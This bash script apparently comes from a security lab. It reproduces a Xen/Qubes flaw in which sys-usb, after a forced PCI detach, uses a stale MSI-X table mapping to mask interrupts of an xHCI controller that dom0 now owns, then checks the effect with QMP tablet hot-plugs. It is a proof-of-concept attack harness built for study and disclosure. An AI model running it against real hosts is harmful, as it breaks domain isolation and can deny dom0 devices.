#!/bin/bash
# run09.sh <tag>: stale MSI-X table entry after xl pci-detach -f (old owner sys-usb, new owner dom0)
set -u
TAG=${1:?tag}
L=<lab>; D0=$L/d0; OUT=$L/logs/run09-$TAG.log
DEV=0000:00:11.0; STALE=15
exec > >(tee -a "$OUT") 2>&1
qmp() { python3 $L/qmp_cmd.py "$1"; }
in_usb() { timeout 120 $D0 "qvm-run --pass-io -u root sys-usb '$1'"; }
tablets() { timeout 60 $D0 "dmesg | grep -c -E 'usb [0-9]+-[0-9]+: Product: QEMU USB Tablet'"; }
dom0_usb_log() {
  timeout 60 $D0 "echo \"dom0 xhci interrupts: \$(grep -E 'xhci' /proc/interrupts | tr -s ' ' | cut -c1-160)\"; dmesg | grep -E 'usb [0-9]+-[0-9]+|xhci_hcd 0000:00:11.0' | tail -n ${1:-6}"
}
xen_state() {
  echo "--- Xen state: $1 ---"
  timeout 120 $D0 'xl dmesg -c >/dev/null; xl debug-key Q; xl debug-key M; xl debug-key i; sleep 2; xl dmesg > /tmp/lab-keys.txt
    line=$(grep -E "0000:00:11.0" /tmp/lab-keys.txt | head -n 1); echo "$line"
    irqs=$(echo "$line" | sed -n "s/.*MSIs < \([0-9 ]*\)>.*/\1/p")
    for q in $irqs; do grep -E "MSI-X +$q vec" /tmp/lab-keys.txt; grep -E "IRQ: *$q vec" /tmp/lab-keys.txt | cut -c1-170; done'
}
echo "=== run 09 ($TAG): stale MSI-X table entry after xl pci-detach -f; old owner sys-usb, new owner dom0 ==="
echo "L0 boot_id=$(cat /proc/sys/kernel/random/boot_id) ksm_run=$(cat /sys/kernel/mm/ksm/run) utc=$(date -u +%FT%TZ)"
for i in $(seq 1 60); do timeout 30 $D0 'qvm-check --quiet --running sys-usb' 2>/dev/null && break; sleep 10; done
sleep 20
timeout 120 $D0 'echo "dom0_boot_id=$(cat /proc/sys/kernel/random/boot_id)"; xl dmesg | grep -m1 "Xen version"; sha256sum /boot/xen-4.19.6.gz; xl info | grep -E "^(xen_version|xen_commandline)"; xl list'
GBDF=$(in_usb "lspci -D -n -d 1033:0194 | cut -d\" \" -f1" | tr -d '\r\n')
echo "xHCI in sys-usb: $GBDF"
echo "=== 1. sys-usb (old owner, attacker is root there): unbind xhci_hcd, bind one vector (entry $STALE) ==="
timeout 120 $D0 'qvm-run --pass-io -u root sys-usb "cat > /root/msix-stale && chmod +x /root/msix-stale && sha256sum /root/msix-stale"' < $L/msix-stale
in_usb "echo $GBDF > /sys/bus/pci/drivers/xhci_hcd/unbind && echo XHCI_UNBOUND_IN_SYS_USB; /root/msix-stale setup $GBDF $STALE"
xen_state "sys-usb owns the device, entry $STALE bound"
echo "=== 2. dom0 admin: xl pci-detach -f sys-usb $DEV (sys-usb keeps running) ==="
timeout 180 $D0 "xl pci-detach -f sys-usb $DEV; echo pci_detach_rc=\$?; xl list | grep -E 'sys-usb'; xl pci-assignable-list"
xen_state "after xl pci-detach -f"
echo "=== 3. dom0 takes the device back and binds xhci_hcd ==="
timeout 180 $D0 "xl pci-assignable-remove $DEV; echo assignable_remove_rc=\$?; modprobe xhci_pci; echo $DEV > /sys/bus/pci/drivers/xhci_hcd/bind; echo bind_rc=\$?; sleep 5; lspci -k -s 00:11.0 | grep -E 'driver|USB'"
dom0_usb_log 8
xen_state "dom0 owns and uses the device"
echo "=== 4. baseline: plug a USB tablet into the xHCI (L0 QMP) while nothing is masked ==="
N0=$(tablets); qmp '{"execute":"device_add","arguments":{"driver":"usb-tablet","bus":"ptxhci.0","id":"tab1"}}'
sleep 8; N1=$(tablets); dom0_usb_log 4; echo "TABLET_SEEN_BASELINE=$([ "$N1" -gt "$N0" ] && echo yes || echo no)"
qmp '{"execute":"device_del","arguments":{"id":"tab1"}}'
sleep 6; dom0_usb_log 3
echo "=== 5. sys-usb reads vector control of entries 0-2 through its old table address ==="
in_usb "/root/msix-stale read $GBDF 0 0x3000 0 3"
echo "=== 6. sys-usb writes mask=1 to entries 0-2 through its old table address ==="
in_usb "/root/msix-stale write $GBDF 0 0x3000 0 3 1"
xen_state "after sys-usb's stale mask write"
echo "=== 7. plug the tablet again while sys-usb holds the mask bits it wrote ==="
N2=$(tablets); qmp '{"execute":"device_add","arguments":{"driver":"usb-tablet","bus":"ptxhci.0","id":"tab2"}}'
sleep 12; N3=$(tablets); dom0_usb_log 4; echo "TABLET_SEEN_AFTER_STALE_MASK=$([ "$N3" -gt "$N2" ] && echo yes || echo no)"
echo "=== 8. sys-usb writes mask=0 (unmask) to entries 0-2 ==="
in_usb "/root/msix-stale write $GBDF 0 0x3000 0 3 0"
sleep 8; N4=$(tablets); dom0_usb_log 4; echo "TABLET_SEEN_AFTER_STALE_UNMASK=$([ "$N4" -gt "$N2" ] && echo yes || echo no)"
xen_state "after sys-usb's stale unmask write"
qmp '{"execute":"device_del","arguments":{"id":"tab2"}}'
sleep 3
echo "=== 9. normal use afterwards: give the device back to a restarted sys-usb ==="
timeout 400 $D0 "qvm-shutdown --wait --timeout 120 sys-usb; echo $DEV > /sys/bus/pci/drivers/xhci_hcd/unbind; xl pci-assignable-add $DEV; echo assignable_add_rc=\$?; qvm-start sys-usb; echo start_rc=\$?; qvm-pci list | grep 00_11.0 | grep -v 'any device'"
in_usb "lspci -k -s ${GBDF#0000:} | grep -E 'driver'; lsusb | head -3"
echo "RUN09_DONE $(date -u +%FT%TZ)"
